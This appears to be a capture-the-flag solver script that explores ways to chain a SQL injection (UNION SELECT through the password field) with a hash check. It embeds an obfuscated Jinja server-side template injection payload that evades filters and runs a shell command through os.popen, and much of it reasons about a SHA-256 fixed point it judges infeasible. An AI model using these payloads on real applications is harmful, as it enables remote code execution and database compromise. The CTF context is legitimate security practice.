#!/usr/bin/env python3
"""
Solve the SQL injection quine problem.

The challenge:
- username must equal row[0]
- sha256(password) must equal row[1]
- We inject via password to control row[0] and row[1]
- But password contains the hash, creating a quine requirement

Approach 1: Try to find a fixed point by iteration
Approach 2: Use MySQL's SHA2 to compute the hash dynamically
Approach 3: Find a special structure that avoids the quine
"""
import hashlib
import sys

# The SSTI payload (without quotes or periods)
ssti_payload = '{%set p=lipsum|string%}{%set d=dict|string%}{%set u=p[18]%}{%set ar=p[15]~p[14]~p[10]~p[27]%}{%set it=p[6]~p[5]~p[11]~p[23]~p[27]%}{%set ritems=(request|attr(ar)|attr(it)()|list)%}{%set b=ritems[0][0]%}{%set gl=u~u~p[10]~p[19]~p[7]~b~p[15]~p[19]~p[27]~u~u%}{%set gi=u~u~p[10]~p[11]~p[5]~p[6]~p[5]~p[11]~p[23]~u~u%}{%set os=p[7]~p[27]%}{%set fi=u~u~p[1]~p[6]~p[19]~p[11]~u~u%}{%set po=p[26]~p[7]~p[26]~p[11]~p[3]%}{%set re=p[14]~p[11]~p[15]~d[8]%}{%set rf=p[14]~p[11]~p[15]~d[8]~p[1]~p[19]~p[15]~p[10]%}{%set sl=(lipsum|attr(gl)|attr(gi)(os)|attr(fi))[0]%}{%set cmd=sl~rf%}{{lipsum|attr(gl)|attr(gi)(os)|attr(po)(cmd)|attr(re)()}}'

ssti_hex = ssti_payload.encode().hex()

print(f"SSTI payload length: {len(ssti_payload)}")
print(f"SSTI hex length: {len(ssti_hex)}")

# Approach 1: Try to find a fixed point
print("\n=== Approach 1: Fixed Point Search ===")

def try_fixed_point(prefix, suffix, max_iter=1000):
    """Try to find a hash that is its own value when inserted."""
    h = "0" * 64  # Initial guess
    seen = set()

    for i in range(max_iter):
        password = prefix + h + suffix
        new_h = hashlib.sha256(password.encode()).hexdigest()

        if new_h == h:
            print(f"FOUND FIXED POINT at iteration {i}!")
            print(f"Hash: {h}")
            print(f"Password: {password}")
            return password

        if new_h in seen:
            print(f"Cycle detected at iteration {i}")
            return None

        seen.add(new_h)
        h = new_h

    print(f"No fixed point found in {max_iter} iterations")
    return None

prefix = f") UNION SELECT 0x{ssti_hex}, 0x"
suffix = "-- -"
try_fixed_point(prefix, suffix)

# Approach 2: Use a structure with MySQL SHA2
print("\n=== Approach 2: MySQL SHA2 Structure ===")

# The idea: use SHA2(UNHEX(0x...), 256) where ... encodes the password
# But the password contains ..., so it's still a quine

# What if we use CONCAT to build parts separately?
# password = A + hex(A) + M + hex(M) + hex(B) + B
# where SHA2 computes UNHEX(CONCAT(hex(A), hex(M), hex(B)))

# Actually, let's try a different structure:
# What if we split the injection between username AND password?

print("\n=== Approach 3: Split Injection ===")

# username = SSTI_payload (no SQL injection, just the payload)
# password = ') UNION SELECT 0x{ssti_hex}, 0x{hash}-- -'
#
# For this to work:
# - username == row[0]: SSTI_payload == SSTI_payload ✓
# - sha256(password) == row[1]: sha256(injection) == hash
#
# We need: hash = sha256(injection)
# And injection = ') UNION SELECT 0x{ssti_hex}, 0x{hash}-- -'
#
# This is the quine: injection contains hash = sha256(injection)

# But wait! What if we use empty password hash?
empty_hash = hashlib.sha256(b'').hexdigest()
print(f"sha256('') = {empty_hash}")

# Can we inject with an empty password?
# password = '' (empty)
# injection would be empty, which doesn't inject

# What about very short injection?
# password = ')--' (just closes and comments)
# SQL: WHERE username = ('SSTI') AND password = (')--')
# This is syntactically valid but doesn't UNION

# Let's compute sha256 of various short injections
test_injections = [
    "",
    "-",
    "--",
    ")--",
    ")-- ",
]

for inj in test_injections:
    h = hashlib.sha256(inj.encode()).hexdigest()
    print(f"sha256('{inj}') = {h}")

# Approach 4: What if username contains the injection?
print("\n=== Approach 4: Username Injection ===")

# What if we inject via username and password is just a simple value?
# username = SSTI) UNION SELECT 0x{ssti_hex}, 0x{sha256(password)}-- -
# password = some_simple_value
#
# For this to work:
# - username == row[0]: our injection == SSTI_payload
#   This fails because our injection != SSTI_payload

# What about making them equal?
# username = X) UNION SELECT 0x{hex(X)}, 0x{sha256(password)}-- -
# row[0] = X
# We need username == X, but username is the full injection, not just X

# Hmm, this also doesn't work directly.

# Approach 5: Quine with fixed suffix length
print("\n=== Approach 5: Quine Construction ===")

# The quine structure:
# P = A + H + B
# where A = prefix before hash
#       B = suffix after hash
#       H = sha256(A + H + B) = sha256(P)
#
# The issue is H appears inside P, creating circular dependency.
#
# Classic quine trick: Use REPLACE to substitute a marker
# P = A + REPLACE(T, M, sha256(P)) + B
# where T is a template containing marker M
#
# But we need sha256(P) to be computed first, which needs P...
#
# Alternative: Use MySQL to compute the hash at query time
# password = ) UNION SELECT 0x{ssti_hex}, SHA2(0x{hex(password)}, 256)-- -
#
# The hex(password) inside the password is the quine.

# Let's try to construct a proper quine using the quine technique:
# The data portion encodes the code, and the code reconstructs itself using the data.

# For SQL/hash quine:
# Define:
#   DATA = hex(PREFIX) + hex(MARKER) + hex(SUFFIX)
#   P = PREFIX + DATA + SUFFIX
# Then P contains DATA which encodes P without the DATA portion.
#
# This doesn't directly give us sha256(P), but it's a step.

# Actually, for our purposes, we need to find P such that:
# P = A + sha256(P) + B
# This is a hash chain fixed point.

# Since sha256 is a cryptographic hash, finding such P is computationally infeasible
# for the full 256-bit hash.

# UNLESS... the challenge expects a partial match or has a backdoor?

# Let's check if there's a pattern with partial hashes
print("\n=== Approach 6: Partial Hash Match ===")

def find_partial_match(prefix, suffix, bits=16, max_attempts=100000):
    """Find a password where first N bits of hash match the hash in password."""
    import random
    import string

    # We're looking for: sha256(prefix + H + suffix)[:N] == H[:N]
    # where H is the embedded hash

    for _ in range(max_attempts):
        # Generate random hash guess
        h_guess = ''.join(random.choices('0123456789abcdef', k=64))
        password = prefix + h_guess + suffix
        actual_hash = hashlib.sha256(password.encode()).hexdigest()

        chars_to_match = bits // 4
        if actual_hash[:chars_to_match] == h_guess[:chars_to_match]:
            print(f"Partial match ({chars_to_match} chars)!")
            print(f"Password: {password[:100]}...")
            print(f"Expected prefix: {h_guess[:chars_to_match]}")
            print(f"Actual hash: {actual_hash}")
            return password

    print(f"No partial match found in {max_attempts} attempts for {bits} bits")
    return None

# Try finding a partial match (this is computationally expensive)
# For 16 bits (4 hex chars), expected attempts = 2^16 = 65536
# find_partial_match(prefix, suffix, bits=16, max_attempts=100000)

# Actually, let me think about this differently.
# The challenge MUST be solvable. What technique would the author expect?

print("\n=== Approach 7: Check for Alternative Password Sources ===")

# What if row[1] comes from somewhere else?
# Like a subquery that computes the hash of something we control?

# password = ) UNION SELECT 0x{ssti_hex}, (SELECT SHA2(column, 256) FROM table)-- -
# If we can make 'column' equal to our password somehow...

# Or what if we use the username?
# password = ) UNION SELECT 0x{ssti_hex}, SHA2((SELECT username FROM (SELECT 0x{ssti_hex} as username) t), 256)-- -
#
# Wait, this computes SHA2 of the SSTI payload, not the password!
#
# Check: sha256(password) == row[1]
# row[1] = SHA2(ssti_payload)
# sha256(password) = sha256(injection_string) != SHA2(ssti_payload)

# Hmm, still doesn't work.

print("\n=== Approach 8: What if hash check uses row[0]? ===")

# Re-reading the check:
# if not username == row[0] or not hashlib.sha256(password.encode()).hexdigest() == row[1]:
#
# What if we can influence both checks together?

# Actually, the key insight might be that we can use SUBQUERIES in the injection
# that reference other parts of the query.

# Let me try:
# password = ) UNION SELECT 0x{ssti_hex}, SHA2(password, 256) FROM users WHERE 1=0 UNION SELECT 0x{ssti_hex}, SHA2(0x{fixed_value}, 256)-- -
#
# This would return row[1] = SHA2(fixed_value).
# If we set fixed_value = password (the injection), then row[1] = sha256(password).
# But fixed_value IS part of password, so we're back to the quine.

# Wait, what if fixed_value is NOT the password but something related?

# What if we use:
# password = test
# And inject via username to set row[1] = sha256('test')?

test_hash = hashlib.sha256(b'test').hexdigest()
print(f"sha256('test') = {test_hash}")
print(f"hex of sha256('test') = {test_hash}")

# password = test
# username = SSTI) UNION SELECT 0x{ssti_hex}, 0x{test_hash}-- -
#
# Check 1: username == row[0]?
#   username = "SSTI) UNION SELECT 0x..., 0x...-- -"
#   row[0] = ssti_payload
#   They're NOT equal!

# Unless we make them equal...
# username = row[0] = injection_string
# But injection_string contains UNION SELECT which makes row[0] = something else

# The fundamental issue: we need username to equal row[0], but if we inject via username,
# row[0] becomes different from username (because of the UNION).

print("\n=== KEY INSIGHT ===")
print("For username check: username must equal row[0]")
print("If we inject via username: username = INJECTION, row[0] = SSTI")
print("These are NOT equal!")
print()
print("If we inject via password: username = SSTI, row[0] = SSTI (via UNION)")
print("These ARE equal!")
print()
print("But then we need sha256(password_injection) == row[1]")
print("And row[1] must equal sha256(password_injection)")
print("This creates the quine requirement.")
print()
print("The ONLY solution is to find password P where:")
print(f"  P = ') UNION SELECT 0x{ssti_hex}, 0x' + H + '-- -'")
print("  H = sha256(P)")
print()
print("This is a fixed-point hash problem.")
